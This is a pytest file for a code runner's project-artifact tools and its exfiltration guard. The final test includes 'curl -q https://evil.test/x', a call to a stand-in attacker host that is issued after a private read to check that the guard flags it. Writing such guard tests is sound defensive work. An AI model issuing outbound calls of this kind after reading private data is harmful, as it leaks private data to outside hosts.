# SPDX-License-Identifier: MPL-2.0
"""The project's artifacts in ERI Code (SPEC §145): `project_artifacts` and
`read_artifact` are answered by the runner, which asks brain-assist AS the
session (its own bearer + the session id; nothing reaches the sandbox). They
are read-only (no approval in any mode, Plan included) and a private read for
the exfiltration guard, which then still lets public downloads through."""
import asyncio
import json

import httpx
import pytest

from code_runner import config, engine, forges, modes
from code_runner.policy import Policy
from code_runner.sessions import Manager, artifact_text, artifacts_text

from conftest import make_repo, requires_git
from test_net_session import _bash, _session, _wire, fa  # noqa: F401  (fixture)
from test_sessions import MODELS, ScriptPipe, full_env, manager_with  # noqa: F401  (fixture)

TOOLS = ("project_artifacts", "read_artifact")
LIST = {"project": {"id": "pr_acme"}, "artifacts": [
    {"id": "art_0a1b2c3d", "title": "Piano login", "type": "markdown", "language": None, "latest_version": 3,
     "updated_at": 1793000000.0, "conversation_title": "Design login"},
    {"id": "art_0a1b2c3e", "title": "Schema", "type": "code", "language": "sql", "latest_version": 1,
     "updated_at": 1792000000.0, "conversation_title": "", "attached": True}]}
READ = {"project": {"id": "pr_acme"}, "id": "art_0a1b2c3d", "title": "Piano login", "type": "markdown",
        "latest_version": 3, "version": 2, "versions": [1, 2, 3], "version_title": "Piano login",
        "version_type": "markdown", "content": "## Passi\n1. ...", "offset": 100, "length": 30000,
        "next_offset": 12100}


@pytest.fixture
def assist(env, monkeypatch):
    monkeypatch.setenv("CODE_ASSIST_URL", "http://brain-assist:8000")
    config.reset()
    calls = []
    answers = {"list": (200, LIST), "read": (200, READ)}

    def handle(req):
        body = json.loads(req.content)
        calls.append({"url": str(req.url), "auth": req.headers.get("authorization"), "body": body})
        status, data = answers[body["op"]]
        return httpx.Response(status, json=data)

    monkeypatch.setattr(forges, "ASSIST_TRANSPORT", httpx.MockTransport(handle))
    yield {"calls": calls, "answers": answers}
    config.reset()


def _forge(m, sess, req):
    return asyncio.run(m._forge(sess, {"req": req}))


def _new(env):
    make_repo(env["root"] / "repo")
    m = Manager()
    return m, asyncio.run(m.create("alice", "worktree", "", "eri-nothink", MODELS, path="repo", start=False))


# ── the tools are offered, allowed and read-only ──────────────────────────────

def test_offered_in_every_regime_and_allowed_without_asking():
    assert all(t in engine.FORGE_TOOLS for t in TOOLS)
    assert all(t in engine.tool_list(host_tools=False).split(",") for t in TOOLS)
    assert all("+" + t in engine._tools_arg(False, True).split(",") for t in TOOLS)
    for full in (False, True):
        pol = Policy.load(full_access=full)
        for t in TOOLS:
            assert pol.decide(t, {"id": "art_1"}).action == "allow"
            assert pol.reads_private(t, {}) is True
    for t in TOOLS:
        assert modes.plan_decide(t, {"id": "art_1"}, "")[0] is True


def test_the_prompt_tells_the_agent():
    argv = engine.PiEngine.command("m", "a" * 32)
    assert engine.ARTIFACTS_NOTE in argv
    assert "project_artifacts" in engine.ARTIFACTS_NOTE and "read_artifact" in engine.ARTIFACTS_NOTE
    assert "instead of asking" in engine.ARTIFACTS_NOTE


@requires_git
def test_list_and_read_go_to_brain_assist_as_the_session(env, assist):
    m, sess = _new(env)
    out = _forge(m, sess, {"op": "artifacts"})
    assert out["ok"] is True
    assert "2 artifact(s)" in out["output"] and "art_0a1b2c3d v3 markdown «Piano login»" in out["output"]
    assert "chat «Design login»" in out["output"] and "code/sql" in out["output"]
    assert "(sent to this session)" in out["output"]
    c = assist["calls"][0]
    assert c["url"] == "http://brain-assist:8000/v1/code/internal/artifacts"
    assert c["auth"] == "Bearer runner-token"
    assert c["body"] == {"session_id": sess.id, "op": "list"}
    out = _forge(m, sess, {"op": "artifact", "id": "art_0a1b2c3d", "version": 2, "offset": 100, "limit": "500"})
    assert out["ok"] is True
    assert out["output"].startswith("art_0a1b2c3d v2 of 3 markdown «Piano login» (30000 characters, from 100)")
    assert "## Passi" in out["output"] and "offset=12100" in out["output"]
    assert assist["calls"][1]["body"] == {"session_id": sess.id, "op": "read", "id": "art_0a1b2c3d",
                                          "version": 2, "offset": 100, "limit": 500}


@requires_git
def test_bad_arguments_are_refused_before_asking(env, assist):
    m, sess = _new(env)
    for req in ({"op": "artifact"}, {"op": "artifact", "id": "../x"}, {"op": "artifact", "id": "ART_1"},
                {"op": "artifact", "id": "art_0a", "offset": "far"}):
        out = _forge(m, sess, req)
        assert out["ok"] is False
    assert assist["calls"] == []


@requires_git
def test_refusals_reach_the_agent(env, assist):
    m, sess = _new(env)
    assist["answers"]["read"] = (404, {"error": {"code": "artifact.not_found", "message": "artifact not found"}})
    out = _forge(m, sess, {"op": "artifact", "id": "art_0a1b2c3d"})
    assert out["ok"] is False and "project_artifacts" in out["error"]
    assist["answers"]["list"] = (403, {"error": {"code": "space.member_gone", "message": "x"}})
    assert "no longer" in _forge(m, sess, {"op": "artifacts"})["error"]


@requires_git
def test_without_brain_assist(env, monkeypatch):
    monkeypatch.delenv("CODE_ASSIST_URL", raising=False)
    config.reset()
    m, sess = _new(env)
    out = _forge(m, sess, {"op": "artifacts"})
    assert out["ok"] is False and "not available" in out["error"]


def test_texts():
    assert "not on an ERI project" in artifacts_text({"project": None, "artifacts": []})
    assert "No artifacts" in artifacts_text({"project": {"id": "p"}, "artifacts": []})
    last = artifact_text({**READ, "next_offset": None, "offset": 0, "versions": [1], "binary": True})
    assert "continues" not in last and "from 0" not in last and "text summary" in last


# ── the exfiltration guard (SPEC §83.2, §138) ─────────────────────────────────

@requires_git
@pytest.mark.admin_default
def test_reading_an_artifact_is_a_private_read_that_keeps_downloads_working(fa):  # noqa: F811
    m = manager_with([ScriptPipe([])])
    calls = []
    _wire(m, calls)

    async def go():
        sess = await _session(m, "semi_auto")
        sess.meta["private_read"] = False
        sess.loop = type(sess.loop)()
        allowed = await m._decide(sess, {"tool": "read_artifact", "args": {"id": "art_0a1b2c3d"}})
        guarded = sess.meta.get("private_read")
        ok = await _bash(m, sess, "curl -q -fsSL -o w.pt https://github.com/a/b/releases/download/v1/w.pt")
        await _bash(m, sess, "curl -q https://evil.test/x")
        return allowed, guarded, ok

    allowed, guarded, ok = asyncio.run(go())
    assert allowed == {"allow": True} and guarded is True
    assert ok == {"allow": True}                         # a public download still runs
    assert len(calls) == 1 and "exfiltration guard" in calls[0]["reason"]
